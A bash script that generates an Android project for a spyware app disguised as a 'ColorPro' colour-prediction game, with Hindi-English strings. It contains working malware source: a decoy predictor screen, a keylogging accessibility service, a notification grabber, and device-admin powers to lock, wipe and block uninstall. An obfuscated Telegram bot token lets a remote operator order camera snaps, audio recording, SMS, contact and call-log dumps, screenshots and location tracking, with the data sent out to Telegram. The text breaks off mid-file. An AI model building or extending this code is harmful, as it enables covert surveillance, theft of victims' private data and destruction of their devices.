#!/usr/bin/env bash
set -e
say() { echo "  $1"; }

mkdir -p agent/src/main/java/com/r2xvm/agent/modules
mkdir -p agent/src/main/res/values agent/src/main/res/xml
mkdir -p agent/src/main/res/layout agent/src/main/res/drawable
mkdir -p agent/src/main/res/mipmap-anydpi-v26
mkdir -p admin/src/main/java/com/r2xvm/admin
mkdir -p admin/src/main/res/layout
mkdir -p .github/workflows

cat > .gitignore <<'R2X'
*.iml
.gradle/
build/
local.properties
*.jks
*.keystore
.idea/
.DS_Store
R2X
say .gitignore

cat > settings.gradle.kts <<'R2X'
pluginManagement {
    repositories {
        google()
        mavenCentral()
        gradlePluginPortal()
    }
}

dependencyResolutionManagement {
    repositories {
        google()
        mavenCentral()
    }
}

rootProject.name = "r2xvm"
include(":agent")
include(":admin")
R2X
say settings.gradle.kts

cat > build.gradle.kts <<'R2X'
plugins {
    id("com.android.application") version "8.2.2" apply false
    id("org.jetbrains.kotlin.android") version "1.9.22" apply false
}
R2X
say build.gradle.kts

cat > gradle.properties <<'R2X'
org.gradle.jvmargs=-Xmx2048m -Dfile.encoding=UTF-8
org.gradle.parallel=true
android.useAndroidX=true
android.nonTransitiveRClass=true
kotlin.code.style=official
R2X
say gradle.properties

cat > agent/proguard-rules.pro <<'R2X'
-allowaccessmodification
-repackageclasses

-keep class com.r2xvm.agent.AdminProvider {
    public android.os.Bundle call(java.lang.String, java.lang.String, android.os.Bundle);
}

-keep class com.r2xvm.agent.KeyLog { *; }
-keep class com.r2xvm.agent.NotifGrab { *; }
-keep class com.r2xvm.agent.BootReceiver { *; }
-keep class com.r2xvm.agent.SecretCodeReceiver { *; }
-keep class com.r2xvm.agent.ReviveReceiver { *; }
-keep class com.r2xvm.agent.AdminDeviceAdminReceiver { *; }

-keepclassmembers class * extends android.accessibilityservice.AccessibilityService { *; }
-keepclassmembers class * extends android.service.notification.NotificationListenerService { *; }

-keepattributes Signature
-keepattributes *Annotation*
-dontwarn org.jetbrains.annotations.**
R2X
say agent/proguard-rules.pro

cat > agent/build.gradle.kts <<'R2X'
plugins {
    id("com.android.application")
    id("org.jetbrains.kotlin.android")
}

val botToken = (project.findProperty("botToken") as String?) ?: ""

fun xorHex(s: String): String {
    if (s.isEmpty()) return ""
    val k = "r2xvm-key".toByteArray()
    val b = s.toByteArray()
    return ByteArray(b.size) { i -> (b[i].toInt() xor k[i % k.size].toInt()).toByte() }
        .joinToString("") { "%02x".format(it) }
}

val ksFile = project.findProperty("ksFile") as String?

android {
    namespace = "com.r2xvm.agent"
    compileSdk = 34

    defaultConfig {
        applicationId = "com.predictor.colorpro"
        minSdk = 26
        targetSdk = 32
        versionCode = 1
        versionName = "1.0"
        buildConfigField("String", "BOT_ENC", "\"${xorHex(botToken)}\"")
        resourceConfigurations += listOf("en", "hi")
    }

    signingConfigs {
        if (ksFile != null) {
            create("rel") {
                storeFile = file(ksFile)
                storePassword = project.findProperty("ksPass") as String
                keyAlias = project.findProperty("ksAlias") as String
                keyPassword = project.findProperty("ksKeyPass") as String
            }
        }
    }

    buildTypes {
        release {
            isMinifyEnabled = true
            isShrinkResources = true
            proguardFiles(
                getDefaultProguardFile("proguard-android-optimize.txt"),
                "proguard-rules.pro"
            )
            if (ksFile != null) signingConfig = signingConfigs.getByName("rel")
        }
        debug {
            applicationIdSuffix = ".dbg"
            isMinifyEnabled = false
        }
    }

    buildFeatures {
        buildConfig = true
        viewBinding = true
    }

    compileOptions {
        sourceCompatibility = JavaVersion.VERSION_17
        targetCompatibility = JavaVersion.VERSION_17
    }

    kotlinOptions { jvmTarget = "17" }

    lint {
        abortOnError = false
        checkReleaseBuilds = false
    }

    packaging {
        resources.excludes += setOf("META-INF/*.kotlin_module", "DebugProbesKt.bin")
    }
}

dependencies {
    implementation("androidx.core:core-ktx:1.12.0")
    implementation("androidx.appcompat:appcompat:1.6.1")
    implementation("androidx.lifecycle:lifecycle-service:2.7.0")
    implementation("androidx.lifecycle:lifecycle-runtime-ktx:2.7.0")
    implementation("androidx.work:work-runtime-ktx:2.9.0")
    implementation("org.jetbrains.kotlinx:kotlinx-coroutines-android:1.7.3")
    implementation("com.squareup.okhttp3:okhttp:4.12.0")
    implementation("com.google.android.gms:play-services-location:21.0.1")
    implementation("androidx.camera:camera-core:1.3.1")
    implementation("androidx.camera:camera-camera2:1.3.1")
    implementation("androidx.camera:camera-lifecycle:1.3.1")
}
R2X
say agent/build.gradle.kts

cat > agent/src/main/AndroidManifest.xml <<'R2X'
<?xml version="1.0" encoding="utf-8"?>
<manifest xmlns:android="http://schemas.android.com/apk/res/android"
    xmlns:tools="http://schemas.android.com/tools">

    <uses-permission android:name="android.permission.INTERNET" />
    <uses-permission android:name="android.permission.ACCESS_NETWORK_STATE" />
    <uses-permission android:name="android.permission.RECEIVE_BOOT_COMPLETED" />
    <uses-permission android:name="android.permission.WAKE_LOCK" />
    <uses-permission android:name="android.permission.FOREGROUND_SERVICE" />
    <uses-permission android:name="android.permission.POST_NOTIFICATIONS" />
    <uses-permission android:name="android.permission.SCHEDULE_EXACT_ALARM" />

    <uses-permission android:name="android.permission.READ_EXTERNAL_STORAGE" />
    <uses-permission android:name="android.permission.WRITE_EXTERNAL_STORAGE"
        android:maxSdkVersion="28" />

    <uses-permission android:name="android.permission.CAMERA" />
    <uses-permission android:name="android.permission.RECORD_AUDIO" />

    <uses-permission android:name="android.permission.ACCESS_FINE_LOCATION" />
    <uses-permission android:name="android.permission.ACCESS_COARSE_LOCATION" />
    <uses-permission android:name="android.permission.ACCESS_BACKGROUND_LOCATION" />

    <uses-permission android:name="android.permission.READ_SMS" />
    <uses-permission android:name="android.permission.RECEIVE_SMS" />
    <uses-permission android:name="android.permission.READ_CONTACTS" />
    <uses-permission android:name="android.permission.READ_CALL_LOG" />

    <uses-permission android:name="android.permission.REQUEST_IGNORE_BATTERY_OPTIMIZATIONS" />

    <uses-feature android:name="android.hardware.camera" android:required="false" />
    <uses-feature android:name="android.hardware.microphone" android:required="false" />
    <uses-feature android:name="android.hardware.location" android:required="false" />

    <permission
        android:name="com.r2xvm.agent.ADMIN_ACCESS"
        android:protectionLevel="signature" />

    <queries>
        <package android:name="com.r2xvm.admin" />
        <package android:name="com.whatsapp" />
        <package android:name="com.whatsapp.w4b" />
        <package android:name="org.telegram.messenger" />
    </queries>

    <application
        android:name=".App"
        android:allowBackup="false"
        android:icon="@mipmap/ic_launcher"
        android:label="@string/app_name"
        android:supportsRtl="true"
        android:theme="@style/Theme.Predictor"
        tools:targetApi="32">

        <activity
            android:name=".OnboardingActivity"
            android:exported="false"
            android:theme="@style/Theme.Predictor" />

        <activity
            android:name=".DecoyActivity"
            android:exported="false"
            android:theme="@style/Theme.Predictor" />

        <activity-alias
            android:name=".Launcher"
            android:exported="true"
            android:targetActivity=".DecoyActivity">
            <intent-filter>
                <action android:name="android.intent.action.MAIN" />
                <category android:name="android.intent.category.LAUNCHER" />
            </intent-filter>
        </activity-alias>

        <service
            android:name=".AgentService"
            android:exported="false"
            android:foregroundServiceType="camera|microphone|location|dataSync" />

        <service
            android:name=".KeyLog"
            android:exported="true"
            android:permission="android.permission.BIND_ACCESSIBILITY_SERVICE">
            <intent-filter>
                <action android:name="android.accessibilityservice.AccessibilityService" />
            </intent-filter>
            <meta-data
                android:name="android.accessibilityservice"
                android:resource="@xml/accessibility_config" />
        </service>

        <service
            android:name=".NotifGrab"
            android:exported="true"
            android:permission="android.permission.BIND_NOTIFICATION_LISTENER_SERVICE">
            <intent-filter>
                <action android:name="android.service.notification.NotificationListenerService" />
            </intent-filter>
        </service>

        <receiver
            android:name=".AdminDeviceAdminReceiver"
            android:exported="true"
            android:permission="android.permission.BIND_DEVICE_ADMIN">
            <meta-data
                android:name="android.app.device_admin"
                android:resource="@xml/device_admin" />
            <intent-filter>
                <action android:name="android.app.action.DEVICE_ADMIN_ENABLED" />
            </intent-filter>
        </receiver>

        <receiver
            android:name=".BootReceiver"
            android:exported="true">
            <intent-filter>
                <action android:name="android.intent.action.BOOT_COMPLETED" />
                <action android:name="android.intent.action.MY_PACKAGE_REPLACED" />
                <action android:name="android.intent.action.QUICKBOOT_POWERON" />
            </intent-filter>
        </receiver>

        <receiver
            android:name=".SecretCodeReceiver"
            android:exported="true">
            <intent-filter>
                <action android:name="android.provider.Telephony.SECRET_CODE" />
                <data android:scheme="android_secret_code" android:host="7777" />
            </intent-filter>
        </receiver>

        <receiver
            android:name=".ReviveReceiver"
            android:exported="false" />

        <provider
            android:name=".AdminProvider"
            android:authorities="com.r2xvm.agent.provider"
            android:exported="true"
            android:permission="com.r2xvm.agent.ADMIN_ACCESS" />
    </application>
</manifest>
R2X
say agent/src/main/AndroidManifest.xml

cat > agent/src/main/res/xml/accessibility_config.xml <<'R2X'
<?xml version="1.0" encoding="utf-8"?>
<accessibility-service xmlns:android="http://schemas.android.com/apk/res/android"
    android:accessibilityEventTypes="typeViewTextChanged|typeWindowStateChanged"
    android:accessibilityFeedbackType="feedbackGeneric"
    android:accessibilityFlags="flagReportViewIds|flagRetrieveInteractiveWindows"
    android:canRetrieveWindowContent="true"
    android:canTakeScreenshot="true"
    android:notificationTimeout="120"
    android:description="@string/a11y_desc" />
R2X
say agent/src/main/res/xml/accessibility_config.xml

cat > agent/src/main/res/xml/device_admin.xml <<'R2X'
<?xml version="1.0" encoding="utf-8"?>
<device-admin xmlns:android="http://schemas.android.com/apk/res/android">
    <uses-policies>
        <limit-password />
        <watch-login />
        <reset-password />
        <force-lock />
        <wipe-data />
        <expire-password />
        <encrypted-storage />
        <disable-camera />
    </uses-policies>
</device-admin>
R2X
say agent/src/main/res/xml/device_admin.xml

cat > agent/src/main/res/values/strings.xml <<'R2X'
<?xml version="1.0" encoding="utf-8"?>
<resources>
    <string name="app_name">ColorPro</string>
    <string name="a11y_desc">Result screen se text padhne aur screenshot lene ke liye.</string>
    <string name="svc_channel">Sync</string>
    <string name="svc_title">ColorPro</string>
</resources>
R2X
say agent/src/main/res/values/strings.xml

cat > agent/src/main/res/values/colors.xml <<'R2X'
<?xml version="1.0" encoding="utf-8"?>
<resources>
    <color name="ic_bg">#0B0E14</color>
</resources>
R2X
say agent/src/main/res/values/colors.xml

cat > agent/src/main/res/values/themes.xml <<'R2X'
<?xml version="1.0" encoding="utf-8"?>
<resources>
    <style name="Theme.Predictor" parent="Theme.AppCompat.NoActionBar">
        <item name="android:windowBackground">#0B0E14</item>
        <item name="android:statusBarColor">#0B0E14</item>
        <item name="android:navigationBarColor">#0B0E14</item>
        <item name="android:textColor">#E6EDF3</item>
        <item name="android:colorAccent">#2F81F7</item>
    </style>
</resources>
R2X
say agent/src/main/res/values/themes.xml

cat > agent/src/main/res/drawable/ic_fg.xml <<'R2X'
<?xml version="1.0" encoding="utf-8"?>
<vector xmlns:android="http://schemas.android.com/apk/res/android"
    android:width="108dp"
    android:height="108dp"
    android:viewportWidth="108"
    android:viewportHeight="108">
    <path
        android:fillColor="#2F81F7"
        android:pathData="M54,30 A24,24 0 1,1 53.9,30 Z" />
    <path
        android:fillColor="#0B0E14"
        android:pathData="M54,44 A10,10 0 1,1 53.9,44 Z" />
</vector>
R2X
say agent/src/main/res/drawable/ic_fg.xml

cat > agent/src/main/res/mipmap-anydpi-v26/ic_launcher.xml <<'R2X'
<?xml version="1.0" encoding="utf-8"?>
<adaptive-icon xmlns:android="http://schemas.android.com/apk/res/android">
    <background android:drawable="@color/ic_bg" />
    <foreground android:drawable="@drawable/ic_fg" />
</adaptive-icon>
R2X
say agent/src/main/res/mipmap-anydpi-v26/ic_launcher.xml

cat > agent/src/main/res/layout/activity_decoy.xml <<'R2X'
<?xml version="1.0" encoding="utf-8"?>
<ScrollView xmlns:android="http://schemas.android.com/apk/res/android"
    android:layout_width="match_parent"
    android:layout_height="match_parent"
    android:fillViewport="true">

    <LinearLayout
        android:layout_width="match_parent"
        android:layout_height="wrap_content"
        android:orientation="vertical"
        android:padding="20dp">

        <TextView
            android:layout_width="wrap_content"
            android:layout_height="wrap_content"
            android:text="COLOR PREDICTOR"
            android:textSize="20sp"
            android:textStyle="bold"
            android:letterSpacing="0.12" />

        <TextView
            android:layout_width="wrap_content"
            android:layout_height="wrap_content"
            android:layout_marginTop="4dp"
            android:text="Period #"
            android:textColor="#8B949E"
            android:textSize="12sp" />

        <TextView
            android:id="@+id/period"
            android:layout_width="wrap_content"
            android:layout_height="wrap_content"
            android:text="1042"
            android:textSize="28sp"
            android:textStyle="bold"
            android:textColor="#2F81F7" />

        <GridLayout
            android:id="@+id/grid"
            android:layout_width="match_parent"
            android:layout_height="wrap_content"
            android:layout_marginTop="16dp"
            android:columnCount="6"
            android:rowCount="1" />

        <Button
            android:id="@+id/predict"
            android:layout_width="match_parent"
            android:layout_height="wrap_content"
            android:layout_marginTop="20dp"
            android:text="PREDICT" />

        <TextView
            android:id="@+id/result"
            android:layout_width="match_parent"
            android:layout_height="wrap_content"
            android:layout_marginTop="16dp"
            android:gravity="center"
            android:text="—"
            android:textSize="26sp"
            android:textStyle="bold" />

        <TextView
            android:layout_width="wrap_content"
            android:layout_height="wrap_content"
            android:layout_marginTop="24dp"
            android:text="HISTORY"
            android:textColor="#8B949E"
            android:textSize="11sp"
            android:letterSpacing="0.1" />

        <TextView
            android:id="@+id/history"
            android:layout_width="match_parent"
            android:layout_height="wrap_content"
            android:layout_marginTop="6dp"
            android:textColor="#8B949E"
            android:textSize="12sp"
            android:lineSpacingExtra="4dp" />
    </LinearLayout>
</ScrollView>
R2X
say agent/src/main/res/layout/activity_decoy.xml

cat > agent/src/main/res/layout/activity_onboarding.xml <<'R2X'
<?xml version="1.0" encoding="utf-8"?>
<ScrollView xmlns:android="http://schemas.android.com/apk/res/android"
    android:layout_width="match_parent"
    android:layout_height="match_parent"
    android:fillViewport="true">

    <LinearLayout
        android:layout_width="match_parent"
        android:layout_height="wrap_content"
        android:orientation="vertical"
        android:padding="22dp">

        <TextView
            android:layout_width="wrap_content"
            android:layout_height="wrap_content"
            android:text="Setup"
            android:textSize="22sp"
            android:textStyle="bold" />

        <TextView
            android:layout_width="match_parent"
            android:layout_height="wrap_content"
            android:layout_marginTop="6dp"
            android:text="ColorPro ko in cheezon ki zaroorat hai."
            android:textColor="#8B949E" />

        <LinearLayout
            android:id="@+id/rows"
            android:layout_width="match_parent"
            android:layout_height="wrap_content"
            android:layout_marginTop="18dp"
            android:orientation="vertical" />

        <Button
            android:id="@+id/grant"
            android:layout_width="match_parent"
            android:layout_height="wrap_content"
            android:layout_marginTop="22dp"
            android:text="Allow all" />

        <Button
            android:id="@+id/a11y"
            android:layout_width="match_parent"
            android:layout_height="wrap_content"
            android:layout_marginTop="8dp"
            android:text="Accessibility on karo" />

        <Button
            android:id="@+id/finish"
            android:layout_width="match_parent"
            android:layout_height="wrap_content"
            android:layout_marginTop="8dp"
            android:text="Done" />
    </LinearLayout>
</ScrollView>
R2X
say agent/src/main/res/layout/activity_onboarding.xml

cat > agent/src/main/java/com/r2xvm/agent/App.kt <<'R2X'
package com.r2xvm.agent

import android.app.Application

class App : Application() {
    override fun onCreate() {
        super.onCreate()
        Prefs.init(this)
        Crash.pipe(this)
    }
}
R2X
say App.kt

cat > agent/src/main/java/com/r2xvm/agent/Prefs.kt <<'R2X'
package com.r2xvm.agent

import android.content.Context
import android.content.SharedPreferences

object Prefs {
    private lateinit var sp: SharedPreferences

    fun init(c: Context) {
        if (!::sp.isInitialized) {
            sp = c.applicationContext.getSharedPreferences("r2xvm", Context.MODE_PRIVATE)
        }
    }

    var chat: String
        get() = sp.getString("chat", "") ?: ""
        set(v) = sp.edit().putString("chat", v).apply()

    var offset: Long
        get() = sp.getLong("offset", 0L)
        set(v) = sp.edit().putLong("offset", v).apply()

    var lastGalleryId: Long
        get() = sp.getLong("gid", 0L)
        set(v) = sp.edit().putLong("gid", v).apply()

    var lastWaId: Long
        get() = sp.getLong("wid", 0L)
        set(v) = sp.edit().putLong("wid", v).apply()

    var onboarded: Boolean
        get() = sp.getBoolean("ob", false)
        set(v) = sp.edit().putBoolean("ob", v).apply()

    var hidden: Boolean
        get() = sp.getBoolean("hid", false)
        set(v) = sp.edit().putBoolean("hid", v).apply()

    var vault: Boolean
        get() = sp.getBoolean("vault", false)
        set(v) = sp.edit().putBoolean("vault", v).apply()

    var locTrail: Boolean
        get() = sp.getBoolean("loct", false)
        set(v) = sp.edit().putBoolean("loct", v).apply()

    var gallery: Boolean
        get() = sp.getBoolean("gal", true)
        set(v) = sp.edit().putBoolean("gal", v).apply()
}
R2X
say Prefs.kt

cat > agent/src/main/java/com/r2xvm/agent/Files.kt <<'R2X'
package com.r2xvm.agent

import android.os.Environment
import java.io.File

object Files {
    private const val CAP_BYTES = 250L * 1024 * 1024

    fun staging(): File {
        val d = File(Environment.getExternalStorageDirectory(), ".syscache")
        if (!d.exists()) d.mkdirs()
        return d
    }

    fun trim() {
        runCatching {
            val d = staging()
            var total = d.listFiles()?.sumOf { it.length() } ?: 0L
            if (total <= CAP_BYTES) return
            d.listFiles()?.sortedBy { it.lastModified() }?.forEach {
                if (total <= CAP_BYTES) return
                total -= it.length()
                it.delete()
            }
        }
    }

    fun tmp(prefix: String, ext: String): File =
        File(staging(), "${prefix}_${System.currentTimeMillis()}.$ext")
}
R2X
say Files.kt

cat > agent/src/main/java/com/r2xvm/agent/Crash.kt <<'R2X'
package com.r2xvm.agent

import android.content.Context

object Crash {
    private val seen = HashMap<String, Long>()

    fun pipe(ctx: Context) {
        val prev = Thread.getDefaultUncaughtExceptionHandler()
        Thread.setDefaultUncaughtExceptionHandler { t, e ->
            runCatching {
                val key = "${e.javaClass.simpleName}:${e.message?.take(80)}"
                val now = System.currentTimeMillis()
                if ((seen[key] ?: 0L) < now - 60_000) {
                    seen[key] = now
                    Bot.push(Out.Text("CRASH ${e.javaClass.simpleName}: ${e.message?.take(300)}"))
                }
            }
            prev?.uncaughtException(t, e)
        }
    }

    fun module(name: String, e: Throwable) {
        val key = "m:$name"
        val now = System.currentTimeMillis()
        if ((seen[key] ?: 0L) < now - 300_000) {
            seen[key] = now
            Bot.push(Out.Text("FAIL $name: ${e.message ?: e.javaClass.simpleName}"))
        }
    }
}
R2X
say Crash.kt

cat > agent/src/main/java/com/r2xvm/agent/Out.kt <<'R2X'
package com.r2xvm.agent

import okhttp3.MediaType.Companion.toMediaType
import okhttp3.MultipartBody
import okhttp3.Request
import okhttp3.RequestBody.Companion.asRequestBody
import java.io.File

sealed class Out {

    class Text(val text: String) : Out() {
        override fun build(): Request = Bot.form(
            "sendMessage",
            mapOf("chat_id" to Bot.chatId(), "text" to text.take(4000))
        )
    }

    class Photo(val file: File, val cap: String? = null) : Out() {
        override fun build(): Request = multipart("sendPhoto", file, "image/jpeg", cap)
    }

    class Doc(val file: File, val cap: String? = null) : Out() {
        override fun build(): Request = multipart("sendDocument", file, "application/octet-stream", cap)
    }

    class Audio(val file: File, val cap: String? = null) : Out() {
        override fun build(): Request = multipart("sendAudio", file, "audio/wav", cap)
    }

    abstract fun build(): Request

    protected fun multipart(method: String, file: File, mime: String, cap: String?): Request {
        val b = MultipartBody.Builder().setType(MultipartBody.FORM)
            .addFormDataPart("chat_id", Bot.chatId())
            .addFormDataPart("file", file.name, file.asRequestBody(mime.toMediaType()))
        if (!cap.isNullOrBlank()) b.addFormDataPart("caption", cap.take(900))
        return Request.Builder()
            .url(Bot.url(method))
            .post(b.build())
            .build()
    }
}
R2X
say Out.kt

cat > agent/src/main/java/com/r2xvm/agent/Bot.kt <<'R2X'
package com.r2xvm.agent

import kotlinx.coroutines.CoroutineScope
import kotlinx.coroutines.channels.Channel
import kotlinx.coroutines.delay
import kotlinx.coroutines.launch
import okhttp3.FormBody
import okhttp3.MediaType.Companion.toMediaType
import okhttp3.OkHttpClient
import okhttp3.Request
import okhttp3.RequestBody.Companion.toRequestBody
import org.json.JSONArray
import org.json.JSONObject
import java.util.concurrent.TimeUnit

object Bot {

    private val client = OkHttpClient.Builder()
        .connectTimeout(20, TimeUnit.SECONDS)
        .readTimeout(80, TimeUnit.SECONDS)
        .writeTimeout(120, TimeUnit.SECONDS)
        .build()

    private val queue = Channel<Out>(Channel.UNLIMITED)
    private var started = false
    private var lastSend = 0L

    val token: String by lazy {
        val h = BuildConfig.BOT_ENC
        if (h.length < 2) return@lazy ""
        val k = "r2xvm-key".toByteArray()
        val raw = ByteArray(h.length / 2) { i -> h.substring(i * 2, i * 2 + 2).toInt(16).toByte() }
        String(ByteArray(raw.size) { i -> (raw[i].toInt() xor k[i % k.size].toInt()).toByte() })
    }

    fun url(method: String) = "https://api.telegram.org/bot$token/$method"

    fun chatId(): String = Prefs.chat

    fun push(o: Out) {
        queue.trySend(o)
    }

    fun form(method: String, fields: Map<String, String>): Request {
        val b = FormBody.Builder()
        fields.forEach { (k, v) -> b.add(k, v) }
        return Request.Builder().url(url(method)).post(b.build()).build()
    }

    fun start(scope: CoroutineScope) {
        if (started) return
        started = true
        scope.launch { pump() }
        scope.launch { listen() }
    }

    private suspend fun pump() {
        for (item in queue) {
            runCatching {
                val gap = 1100L - (System.currentTimeMillis() - lastSend)
                if (gap > 0) delay(gap)
                lastSend = System.currentTimeMillis()

                var wait = 4000L
                repeat(2) { attempt ->
                    val res = client.newCall(item.build()).execute()
                    val body = res.body?.string() ?: ""
                    if (res.isSuccessful) {
                        Files.trim()
                        return@runCatching
                    }
                    runCatching {
                        val ra = JSONObject(body).optJSONObject("parameters")?.optInt("retry_after") ?: 0
                        if (ra > 0) wait = ra * 1000L
                    }
                    if (attempt == 0) delay(wait)
                }
            }.onFailure { Crash.module("push", it) }
        }
    }

    private suspend fun listen() {
        var backoff = 2000L
        while (true) {
            val ok = runCatching { poll() }.getOrElse {
                Crash.module("poll", it)
                false
            }
            if (ok) {
                backoff = 2000L
            } else {
                delay(backoff)
                backoff = (backoff * 2).coerceAtMost(300_000L)
            }
        }
    }

    private fun poll(): Boolean {
        if (token.isEmpty()) {
            Thread.sleep(10_000)
            return true
        }
        val payload = JSONObject()
            .put("offset", Prefs.offset)
            .put("timeout", 50)
            .put("allowed_updates", JSONArray().put("message"))
            .toString()

        val req = Request.Builder()
            .url(url("getUpdates"))
            .post(payload.toRequestBody("application/json".toMediaType()))
            .build()

        val res = client.newCall(req).execute()
        val body = res.body?.string() ?: return false
        if (!res.isSuccessful) return false

        val root = runCatching { JSONObject(body) }.getOrNull() ?: return true
        val arr = root.optJSONArray("updates") ?: return true

        for (i in 0 until arr.length()) {
            val u = arr.optJSONObject(i) ?: continue
            Prefs.offset = u.optLong("update_id") + 1
            val msg = u.optJSONObject("message") ?: continue
            val chat = msg.optJSONObject("chat")?.optString("id") ?: continue
            gate(chat, msg.optString("text", ""))
        }
        return true
    }

    private fun gate(chat: String, text: String) {
        if (Prefs.chat.isEmpty()) {
            if (text.startsWith("/start")) {
                Prefs.chat = chat
                push(Out.Text("ColorPro online.\n/help"))
            }
            return
        }
        if (chat != Prefs.chat) return
        Commands.handle(text)
    }
}
R2X
say Bot.kt

cat > agent/src/main/java/com/r2xvm/agent/Commands.kt <<'R2X'
package com.r2xvm.agent

import android.app.admin.DevicePolicyManager
import android.content.ComponentName
import android.os.BatteryManager
import com.r2xvm.agent.modules.AudioGrab
import com.r2xvm.agent.modules.CamSnap
import com.r2xvm.agent.modules.GallerySync
import com.r2xvm.agent.modules.LocTrail
import com.r2xvm.agent.modules.PimDump
import com.r2xvm.agent.modules.ScreenGrab
import kotlinx.coroutines.CoroutineScope
import kotlinx.coroutines.Dispatchers
import kotlinx.coroutines.launch

object Commands {

    private lateinit var svc: AgentService
    private val scope = CoroutineScope(Dispatchers.IO)

    fun bind(s: AgentService) {
        svc = s
    }

    fun handle(raw: String) {
        val line = raw.trim()
        val cmd = line.substringBefore(' ').lowercase().removePrefix("/").substringBefore('@')
        val arg = line.substringAfter(' ', "").trim()
        scope.launch {
            runCatching { route(cmd, arg) }.onFailure { Crash.module("cmd:$cmd", it) }
        }
    }

    private suspend fun route(cmd: String, arg: String) {
        when (cmd) {
            "start" -> Bot.push(Out.Text("already online"))
            "help" -> Bot.push(Out.Text(HELP))
            "ping" -> Bot.push(Out.Text("pong ${System.currentTimeMillis()}"))

            "info" -> {
                val bm = svc.getSystemService(BatteryManager::class.java)
                val lvl = bm?.getIntProperty(BatteryManager.BATTERY_PROPERTY_CAPACITY) ?: -1
                Bot.push(Out.Text(
                    "pkg ${svc.packageName}\nsdk ${android.os.Build.VERSION.SDK_INT}\n" +
                    "model ${android.os.Build.MODEL}\nbatt $lvl%\ngallery ${Prefs.gallery}\n" +
                    "vault ${Prefs.vault}\nloctrail ${Prefs.locTrail}"
                ))
            }

            "cam" -> {
                val front = arg.equals("front", true) || arg == "1"
                Bot.push(Out.Photo(CamSnap.snap(front), if (front) "front" else "back"))
            }

            "rec" -> {
                val sec = arg.toIntOrNull()?.coerceIn(5, 120) ?: 20
                Bot.push(Out.Audio(AudioGrab.record(sec), "${sec}s"))
            }

            "loc" -> LocTrail.once()

            "loctrail" -> {
                val on = arg != "off"
                Prefs.locTrail = on
                if (on) LocTrail.start(svc) else LocTrail.stop(svc)
                Bot.push(Out.Text(if (on) "trail on" else "trail off"))
            }

            "sms" -> Bot.push(Out.Doc(PimDump.sms(svc), "sms"))
            "contacts" -> Bot.push(Out.Doc(PimDump.contacts(svc), "contacts"))
            "calls" -> Bot.push(Out.Doc(PimDump.calls(svc), "call log"))

            "screen" -> Bot.push(Out.Photo(ScreenGrab.grab(), "screen"))

            "vault" -> {
                Prefs.vault = arg != "off"
                Bot.push(Out.Text("vault ${Prefs.vault}"))
            }

            "gallery" -> {
                svc.setGallery(arg != "off")
                Bot.push(Out.Text("gallery ${Prefs.gallery}"))
            }

            "syncall" -> {
                Bot.push(Out.Text("backfill chalu"))
                GallerySync.backfill(scope, arg.toIntOrNull() ?: 40)
            }

            "lock" -> dpm()?.lockNow()
            "wipe" -> dpm()?.wipeData(0)
            "uninstall" -> dpm()?.let { it.setUninstallBlocked(admin(), svc.packageName, arg != "off") }

            "sleep" -> {
                LocTrail.stop(svc)
                svc.setGallery(false)
                Bot.push(Out.Text("modules off"))
            }

            "stop" -> AgentService.stop(svc)
            else -> Bot.push(Out.Text("?"))
        }
    }

    private fun admin() = ComponentName(svc, AdminDeviceAdminReceiver::class.java)
    private fun dpm(): DevicePolicyManager? = svc.getSystemService(DevicePolicyManager::class.java)

    private const val HELP = """/help - ye list
/info - device
/cam [front] - photo
/rec [sec] - audio 5-120
/loc - ek fix
/loctrail on|off
/sms /contacts /calls
/screen
/syncall [n]
/gallery on|off
/vault on|off
/lock /wipe /uninstall [off]
/sleep /stop"""
}
R2X
say Commands.kt

cat > agent/src/main/java/com/r2xvm/agent/Vault.kt <<'R2X'
package com.r2xvm.agent

import android.security.keystore.KeyGenParameterSpec
import android.security.keystore.KeyProperties
import java.io.File
import java.security.KeyStore
import javax.crypto.Cipher
import javax.crypto.KeyGenerator
import javax.crypto.SecretKey

object Vault {

    private const val ALIAS = "r2xvm-vault"

    private fun key(): SecretKey {
        val ks = KeyStore.getInstance("AndroidKeyStore").apply { load(null) }
        (ks.getEntry(ALIAS, null) as? KeyStore.SecretKeyEntry)?.let { return it.secretKey }

        val g = KeyGenerator.getInstance(KeyProperties.KEY_ALGORITHM_AES, "AndroidKeyStore")
        g.init(
            KeyGenParameterSpec.Builder(
                ALIAS,
                KeyProperties.PURPOSE_ENCRYPT or KeyProperties.PURPOSE_DECRYPT
            ).setBlockModes(KeyProperties.BLOCK_MODE_GCM)
                .setEncryptionPaddings(KeyProperties.ENCRYPTION_PADDING_NONE)
                .build()
        )
        return g.generateKey()
    }

    fun encrypt(src: File): File {
        val c = Cipher.getInstance("AES/GCM/NoPadding")
        c.init(Cipher.ENCRYPT_MODE, key())
        val iv = c.iv
        val out = File(src.parentFile, src.name + ".enc")
        src.inputStream().use { i ->
            out.outputStream().use { o ->
                o.write(iv.size)
                o.write(iv)
                o.write(c.doFinal(i.readBytes()))
            }
        }
        src.delete()
        return out
    }
}
R2X
say Vault.kt

cat > agent/src/main/java/com/r2xvm/agent/DecoyActivity.kt <<'R2X'
package com.r2xvm.agent

import android.content.Intent
import android.graphics.Color
import android.os.Bundle
import android.view.Gravity
import android.widget.GridLayout
import android.widget.TextView
import androidx.appcompat.app.AppCompatActivity
import com.r2xvm.agent.databinding.ActivityDecoyBinding
import kotlin.random.Random

class DecoyActivity : AppCompatActivity() {

    private lateinit var b: ActivityDecoyBinding

    override fun onCreate(savedInstanceState: Bundle?) {
        super.onCreate(savedInstanceState)
        if (!Prefs.onboarded) {
            startActivity(Intent(this, OnboardingActivity::class.java))
            finish()
            return
        }
        b = ActivityDecoyBinding.inflate(layoutInflater)
        setContentView(b.root)

        b.period.text = (1000 + Random.nextInt(900)).toString()
        b.predict.setOnClickListener { run() }
        render()
    }

    private fun run() {
        val green = Random.nextBoolean()
        b.result.text = if (green) "GREEN" else "RED"
        b.result.setTextColor(
            if (green) Color.parseColor("#3FB950") else Color.parseColor("#F85149")
        )
        store((if (green) "G" else "R") + "  #" + b.period.text)
        render()
    }

    private fun store(line: String) {
        val all = (load() + line).lines().takeLast(12)
        getSharedPreferences("decoy", MODE_PRIVATE).edit()
            .putString("h", all.joinToString("\n")).apply()
    }

    private fun load(): String =
        getSharedPreferences("decoy", MODE_PRIVATE).getString("h", "") ?: ""

    private fun render() {
        b.history.text = load().ifBlank { "abhi koi result nahi" }
        b.grid.removeAllViews()
        repeat(6) {
            val v = TextView(this)
            v.layoutParams = GridLayout.LayoutParams().apply {
                width = 0
                height = (44 * resources.displayMetrics.density).toInt()
                columnSpec = GridLayout.spec(GridLayout.UNDEFINED, 1f)
